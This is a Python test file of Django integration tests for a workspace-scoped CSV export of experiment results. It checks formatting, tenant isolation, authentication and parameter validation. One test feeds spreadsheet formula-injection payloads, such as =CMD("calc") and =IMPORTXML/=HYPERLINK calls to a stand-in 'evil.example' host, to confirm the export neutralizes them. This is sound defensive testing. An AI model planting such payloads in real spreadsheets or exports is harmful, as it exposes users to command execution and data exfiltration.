"""Real-DB tests for workspace-scoped CSV export on DatasetResultsView."""

from __future__ import annotations

import csv
import io
import uuid

import pytest
from django.urls import reverse

from accounts.models.organization import Organization
from accounts.models.workspace import Workspace
from model_hub.models.dataset_versions import DatasetVersion, DatasetVersionItem
from model_hub.models.develop_dataset import Dataset
from model_hub.models.experiments import (
    DatasetBaseline,
    ExperimentRun,
    ExperimentRunItem,
)
from model_hub.services.experiment_run_creation import create_experiment_run
from model_hub.services.experiment_run_writes import _RUN_KEY, _digest, _identities
from model_hub.services.external_metrics import (
    ExternalMetricDefinition,
    create_or_reuse_external_metric,
)

pytestmark = [
    pytest.mark.django_db,
    pytest.mark.usefixtures("urlconf_loaded_without_workspace_context"),
]


def _seed_dataset(organization, workspace, user, rows_spec=None):
    dataset = Dataset.no_workspace_objects.create(
        name="CSV Export Dataset",
        organization=organization,
        workspace=workspace,
        user=user,
        column_order=[],
        column_config={},
    )
    version = DatasetVersion.no_workspace_objects.create(dataset=dataset)
    if rows_spec is None:
        rows_spec = [
            (
                {"question": "What is 2+2?", "topic": "math"},
                "4",
                {"split_names": ["test"]},
                "row-1",
            ),
            (
                {"question": 'Say "hello", world', "topic": "greeting"},
                "hello, world",
                {"split_names": ["test"]},
                "row-2",
            ),
            (
                {"question": "Skip me", "topic": "edge"},
                None,
                {"split_names": ["test"]},
                "row-3",
            ),
        ]
    examples = [
        DatasetVersionItem(
            dataset_version=version,
            input=inp,
            expected=exp,
            metadata=meta,
            external_id=ext_id,
        )
        for inp, exp, meta, ext_id in rows_spec
    ]
    DatasetVersionItem.no_workspace_objects.bulk_create(examples)
    examples.sort(key=lambda item: str(item.example_id))
    return dataset, version, examples


def _create_uploaded_run(
    version,
    examples,
    user,
    *,
    name: str = "uploaded-run",
    metric_bindings=(),
):
    run = create_experiment_run(
        run_id=uuid.uuid4(),
        dataset_version=version,
        created_by=user,
        task_kind="external",
        evaluator_metrics=[binding.metric for binding in metric_bindings],
        expected_items=[(example.example_id, 1) for example in examples],
        metadata={"name": name},
    )
    ExperimentRun.no_workspace_objects.filter(pk=run.id).update(status="completed")
    run.refresh_from_db()
    assert run.experiment_id is None
    return run


def _results_url(dataset):
    return reverse("dataset-results", kwargs={"dataset_id": dataset.id})


def _parse_csv(response) -> tuple[list[str], list[dict[str, str]]]:
    text = response.content.decode("utf-8")
    reader = csv.DictReader(io.StringIO(text, newline=""))
    assert reader.fieldnames is not None
    return list(reader.fieldnames), list(reader)


def test_uploaded_run_csv_export_returns_rfc4180_rows_and_eval_cells(
    auth_client, organization, workspace, user
):
    dataset, version, examples = _seed_dataset(organization, workspace, user)
    binding = create_or_reuse_external_metric(
        dataset=dataset,
        user=user,
        definition=ExternalMetricDefinition(
            name="Accuracy",
            output_type="numeric",
            source_hash="b" * 64,
            higher_is_better=True,
        ),
    )
    run = _create_uploaded_run(
        version,
        examples,
        user,
        name="External Upload A",
        metric_bindings=[binding],
    )

    by_ext = {example.external_id: example for example in examples}
    ex1, ex2, ex3 = by_ext["row-1"], by_ext["row-2"], by_ext["row-3"]

    # Row 0: assessed numeric score (including negative numeric value check)
    ExperimentRunItem.no_workspace_objects.create(
        run=run,
        example_id=ex1.example_id,
        trial_number=1,
        status="completed",
        output="4",
        cost=0.0025,
        latency_ms=120,
        score_refs=[
            {
                "metric_id": str(binding.metric.id),
                "evaluator_version_id": str(binding.version.id),
                "status": "assessed",
                "value": 0.95,
            }
        ],
    )
    # Row 1: quoted commas and quotes + negative numeric score stays numeric
    ExperimentRunItem.no_workspace_objects.create(
        run=run,
        example_id=ex2.example_id,
        trial_number=1,
        status="completed",
        output='He said "hello, world"',
        cost=0.001,
        latency_ms=85,
        score_refs=[
            {
                "metric_id": str(binding.metric.id),
                "evaluator_version_id": str(binding.version.id),
                "status": "assessed",
                "value": -0.5,
            }
        ],
    )
    # Row 2: skipped / N/A eval result
    ExperimentRunItem.no_workspace_objects.create(
        run=run,
        example_id=ex3.example_id,
        trial_number=1,
        status="completed",
        output="not applicable",
        score_refs=[
            {
                "metric_id": str(binding.metric.id),
                "evaluator_version_id": str(binding.version.id),
                "status": "na",
                "value": None,
            }
        ],
    )

    response = auth_client.get(
        _results_url(dataset),
        {"runs": str(run.id), "export": "csv"},
    )
    assert response.status_code == 200
    assert response["Content-Type"] == "text/csv; charset=utf-8"
    assert (
        response["Content-Disposition"]
        == f'attachment; filename="dataset-{dataset.id}-results.csv"'
    )
    assert response["X-Content-Type-Options"] == "nosniff"
    assert response["Cache-Control"] == "no-store"
    assert b"\r\n" in response.content

    headers, rows = _parse_csv(response)
    assert headers == [
        "example_id",
        "row_label",
        "input.question",
        "input.topic",
        "expected",
        "run_id",
        "run_name",
        "status",
        "output",
        "error",
        "latency_ms",
        "cost_usd",
        "eval.Accuracy",
        "eval.Accuracy.status",
    ]
    assert len(rows) == 3

    by_eid = {row["example_id"]: row for row in rows}
    row0 = by_eid[str(ex1.example_id)]
    assert row0["input.question"] == "What is 2+2?"
    assert row0["expected"] == "4"
    assert row0["run_id"] == str(run.id)
    assert row0["run_name"] == "External Upload A"
    assert row0["status"] == "completed"
    assert row0["output"] == "4"
    assert row0["latency_ms"] == "120.0"
    assert row0["cost_usd"] == "0.0025"
    assert row0["eval.Accuracy"] == "0.95"
    assert row0["eval.Accuracy.status"] == "assessed"

    row1 = by_eid[str(ex2.example_id)]
    assert row1["input.question"] == 'Say "hello", world'
    assert row1["output"] == 'He said "hello, world"'
    assert row1["eval.Accuracy"] == "-0.5"
    assert row1["eval.Accuracy.status"] == "assessed"

    row2 = by_eid[str(ex3.example_id)]
    assert row2["eval.Accuracy"] == "N/A"
    assert row2["eval.Accuracy.status"] == "na"


def test_json_behavior_unchanged_when_export_omitted(
    auth_client, organization, workspace, user
):
    dataset, version, examples = _seed_dataset(organization, workspace, user)
    run = _create_uploaded_run(version, examples, user, name="JSON Check Run")
    for example in examples:
        ExperimentRunItem.no_workspace_objects.create(
            run=run,
            example_id=example.example_id,
            trial_number=1,
            status="completed",
            output="ok",
        )

    response = auth_client.get(_results_url(dataset), {"runs": str(run.id)})
    assert response.status_code == 200
    assert response["Content-Type"].startswith("application/json")
    body = response.json()
    assert body["status"] is True
    assert body["result"]["total"] == 3
    assert len(body["result"]["rows"]) == 3


def test_group_csv_export_allows_up_to_8_runs_and_rejects_9_runs(
    auth_client, organization, workspace, user
):
    dataset, version, examples = _seed_dataset(
        organization,
        workspace,
        user,
        rows_spec=[({"prompt": "hi"}, "there", {}, "row-1")],
    )
    runs = [
        _create_uploaded_run(version, examples, user, name=f"Group Run {idx}")
        for idx in range(1, 10)
    ]
    for idx, run in enumerate(runs, start=1):
        ExperimentRunItem.no_workspace_objects.create(
            run=run,
            example_id=examples[0].example_id,
            trial_number=1,
            status="completed",
            output=f"answer-{idx}",
        )

    # Exactly 8 runs succeeds
    ok_response = auth_client.get(
        _results_url(dataset),
        {"runs": ",".join(str(r.id) for r in runs[:8]), "export": "csv"},
    )
    assert ok_response.status_code == 200
    assert ok_response["Content-Type"] == "text/csv; charset=utf-8"
    headers, rows = _parse_csv(ok_response)
    assert len(rows) == 1
    for idx in range(1, 9):
        assert f"Group Run {idx}.output" in headers
        assert rows[0][f"Group Run {idx}.output"] == f"answer-{idx}"

    # 9 UUIDs is rejected with 400
    too_many_uuids = auth_client.get(
        _results_url(dataset),
        {"runs": ",".join(str(r.id) for r in runs), "export": "csv"},
    )
    assert too_many_uuids.status_code == 400

    # 9 short identifiers (under max_length) is also rejected with 400
    too_many_short = auth_client.get(
        _results_url(dataset),
        {"runs": ",".join(f"r{i}" for i in range(9)), "export": "csv"},
    )
    assert too_many_short.status_code == 400


@pytest.mark.parametrize(
    "params",
    [
        {"export": "xml"},
        {"export": "json"},
        {"export": "csv", "unknown_extra": "1"},
        {"export": "csv", "shape": "matrix"},
        {"export": "csv", "ids_only": "true"},
        {"export": "csv", "full": "true", "example_id": str(uuid.uuid4())},
    ],
)
def test_csv_export_rejects_invalid_export_and_unknown_or_incompatible_params(
    auth_client, organization, workspace, user, params
):
    dataset, version, examples = _seed_dataset(organization, workspace, user)
    run = _create_uploaded_run(version, examples, user)
    response = auth_client.get(_results_url(dataset), {"runs": str(run.id), **params})
    assert response.status_code == 400


@pytest.mark.parametrize("other_organization", [False, True])
def test_csv_export_enforces_workspace_and_organization_scoping(
    auth_client, organization, workspace, user, other_organization
):
    own_ds, own_ver, own_examples = _seed_dataset(organization, workspace, user)
    own_run = _create_uploaded_run(own_ver, own_examples, user, name="Own Run")

    foreign_org = (
        Organization.objects.create(name="Foreign Tenant")
        if other_organization
        else organization
    )
    foreign_ws = Workspace.objects.create(
        name="Foreign Workspace",
        organization=foreign_org,
        is_default=False,
        is_active=True,
        created_by=user,
    )
    foreign_ds, foreign_ver, foreign_examples = _seed_dataset(
        foreign_org, foreign_ws, user
    )
    identities = [
        {"example_id": str(example.example_id), "trial_number": 1}
        for example in foreign_examples
    ]
    foreign_run = ExperimentRun.no_workspace_objects.create(
        dataset_version=foreign_ver,
        task_kind="external",
        status="completed",
        ordinal=1,
        metadata={
            "name": "Secret Foreign Run",
            _RUN_KEY: {
                "plan": {
                    "identities": identities,
                    "plan_hash": _digest(_identities(identities)),
                }
            },
        },
        evaluator_versions=[],
    )
    ExperimentRunItem.no_workspace_objects.create(
        run=foreign_run,
        example_id=foreign_examples[0].example_id,
        trial_number=1,
        status="completed",
        output="TOP_SECRET_PAYLOAD",
    )

    # 1. Requesting foreign dataset with export=csv is refused (404) with zero leakage
    resp_foreign_ds = auth_client.get(
        _results_url(foreign_ds),
        {"runs": str(foreign_run.id), "export": "csv"},
    )
    assert resp_foreign_ds.status_code in (403, 404)
    assert "TOP_SECRET_PAYLOAD" not in resp_foreign_ds.content.decode("utf-8")
    assert str(foreign_run.id) not in resp_foreign_ds.content.decode("utf-8")

    # 2. Requesting caller's own dataset with a foreign run id is refused (404)
    resp_foreign_run = auth_client.get(
        _results_url(own_ds),
        {"runs": str(foreign_run.id), "export": "csv"},
    )
    assert resp_foreign_run.status_code in (403, 404)
    assert "TOP_SECRET_PAYLOAD" not in resp_foreign_run.content.decode("utf-8")

    # 3. Mixing own run + foreign run in a group export is refused (404)
    resp_mixed = auth_client.get(
        _results_url(own_ds),
        {"runs": f"{own_run.id},{foreign_run.id}", "export": "csv"},
    )
    assert resp_mixed.status_code in (403, 404)
    assert "TOP_SECRET_PAYLOAD" not in resp_mixed.content.decode("utf-8")


def test_csv_export_unauthenticated_refused(api_client, organization, workspace, user):
    dataset, version, examples = _seed_dataset(organization, workspace, user)
    run = _create_uploaded_run(version, examples, user)
    response = api_client.get(
        _results_url(dataset),
        {"runs": str(run.id), "export": "csv"},
    )
    assert response.status_code in (401, 403)


def test_csv_export_neutralizes_formula_injection_cells_and_headers(
    auth_client, organization, workspace, user
):
    formula_payloads = [
        '=CMD("calc")',
        "+1+1",
        "-2+3",
        "@SUM(A1:A2)",
        '\t=HYPERLINK("http://evil.example")',
        "\r=1+1",
        ' =IMPORTXML("http://evil.example","//a")',
    ]
    rows_spec: list[tuple[dict[str, str], str, dict[str, str], str]] = [
        ({"prompt": payload}, payload, {}, f"row-{idx}")
        for idx, payload in enumerate(formula_payloads)
    ]
    dataset, version, examples = _seed_dataset(
        organization, workspace, user, rows_spec=rows_spec
    )
    binding = create_or_reuse_external_metric(
        dataset=dataset,
        user=user,
        definition=ExternalMetricDefinition(
            name="Safety",
            output_type="numeric",
            source_hash="c" * 64,
            higher_is_better=True,
        ),
    )
    run = _create_uploaded_run(
        version,
        examples,
        user,
        name='=HYPERLINK("http://evil.example")',
        metric_bindings=[binding],
    )
    for example in examples:
        payload = example.input["prompt"]
        ExperimentRunItem.no_workspace_objects.create(
            run=run,
            example_id=example.example_id,
            trial_number=1,
            status="completed",
            output=payload,
            score_refs=[
                {
                    "metric_id": str(binding.metric.id),
                    "evaluator_version_id": str(binding.version.id),
                    "status": "error",
                    "value": None,
                    "explanation": payload,
                }
            ],
        )

    response = auth_client.get(
        _results_url(dataset),
        {"runs": str(run.id), "export": "csv"},
    )
    assert response.status_code == 200
    _, rows = _parse_csv(response)
    assert len(rows) == len(formula_payloads)

    by_eid = {row["example_id"]: row for row in rows}
    for example in examples:
        payload = example.input["prompt"]
        row = by_eid[str(example.example_id)]
        expected_safe = f"'{payload}"
        assert row["input.prompt"] == expected_safe
        assert row["expected"] == expected_safe
        assert row["output"] == expected_safe
        assert row["run_name"] == '\'=HYPERLINK("http://evil.example")'
        assert row["eval.Safety"] == expected_safe
        assert row["eval.Safety.status"] == "error"


def test_csv_export_neutralizes_dangerous_multi_run_header_prefix(
    auth_client, organization, workspace, user
):
    dataset, version, examples = _seed_dataset(
        organization,
        workspace,
        user,
        rows_spec=[({"prompt": "safe"}, "ok", {}, "row-1")],
    )
    run_a = _create_uploaded_run(version, examples, user, name="=CMD()")
    run_b = _create_uploaded_run(version, examples, user, name="+EVIL")
    for run in (run_a, run_b):
        ExperimentRunItem.no_workspace_objects.create(
            run=run,
            example_id=examples[0].example_id,
            trial_number=1,
            status="completed",
            output="done",
        )

    response = auth_client.get(
        _results_url(dataset),
        {"runs": f"{run_a.id},{run_b.id}", "export": "csv"},
    )
    assert response.status_code == 200
    headers, rows = _parse_csv(response)
    assert "'=CMD().output" in headers
    assert "'+EVIL.output" in headers
    assert rows[0]["'=CMD().output"] == "done"
    assert rows[0]["'+EVIL.output"] == "done"


def test_csv_export_respects_search_filter(auth_client, organization, workspace, user):
    dataset, version, examples = _seed_dataset(organization, workspace, user)
    run = _create_uploaded_run(version, examples, user, name="Filtered Upload")
    for example in examples:
        ExperimentRunItem.no_workspace_objects.create(
            run=run,
            example_id=example.example_id,
            trial_number=1,
            status="completed",
            output=f"out-{example.external_id}",
        )

    response = auth_client.get(
        _results_url(dataset),
        {"runs": str(run.id), "search": "2+2", "export": "csv"},
    )
    assert response.status_code == 200
    _, rows = _parse_csv(response)
    assert len(rows) == 1
    assert rows[0]["input.question"] == "What is 2+2?"
    assert rows[0]["output"] == "out-row-1"


def test_csv_export_succeeds_when_pinned_baseline_is_in_another_comparison_group(
    auth_client, organization, workspace, user
):
    dataset, version_a, examples_a = _seed_dataset(
        organization,
        workspace,
        user,
        rows_spec=[({"prompt": "group-a"}, "a", {}, "row-a-1")],
    )
    pinned_run = _create_uploaded_run(
        version_a, examples_a, user, name="Pinned Group A Run"
    )
    ExperimentRunItem.no_workspace_objects.create(
        run=pinned_run,
        example_id=examples_a[0].example_id,
        trial_number=1,
        status="completed",
        output="group-a-output",
    )
    DatasetBaseline.no_workspace_objects.create(
        dataset=dataset,
        run=pinned_run,
        pinned_by=user,
    )

    version_b = DatasetVersion.no_workspace_objects.create(dataset=dataset)
    example_b = DatasetVersionItem.no_workspace_objects.create(
        dataset_version=version_b,
        input={"question": "group-b"},
        expected="b",
        metadata={"split_names": ["test"]},
        external_id="row-b-1",
    )
    uploaded_run = _create_uploaded_run(
        version_b, [example_b], user, name="Uploaded Group B Run"
    )
    ExperimentRunItem.no_workspace_objects.create(
        run=uploaded_run,
        example_id=example_b.example_id,
        trial_number=1,
        status="completed",
        output="group-b-output",
    )

    # Confirm the pinned baseline in comparison group A rejects a plain read without baseline=none.
    incompatible = auth_client.get(
        _results_url(dataset),
        {"runs": str(uploaded_run.id)},
    )
    assert incompatible.status_code == 409

    # Direct export=csv omitting baseline defaults baseline=none and succeeds with 200 CSV.
    response = auth_client.get(
        _results_url(dataset),
        {"runs": str(uploaded_run.id), "export": "csv"},
    )
    assert response.status_code == 200
    assert response["Content-Type"].startswith("text/csv")
    _, rows = _parse_csv(response)
    assert len(rows) == 1
    assert rows[0]["example_id"] == str(example_b.example_id)
    assert rows[0]["run_id"] == str(uploaded_run.id)
    assert rows[0]["run_name"] == "Uploaded Group B Run"
    assert rows[0]["input.question"] == "group-b"
    assert rows[0]["output"] == "group-b-output"

    # Explicit baseline=none also succeeds cleanly.
    explicit = auth_client.get(
        _results_url(dataset),
        {"runs": str(uploaded_run.id), "baseline": "none", "export": "csv"},
    )
    assert explicit.status_code == 200
    _, explicit_rows = _parse_csv(explicit)
    assert explicit_rows == rows
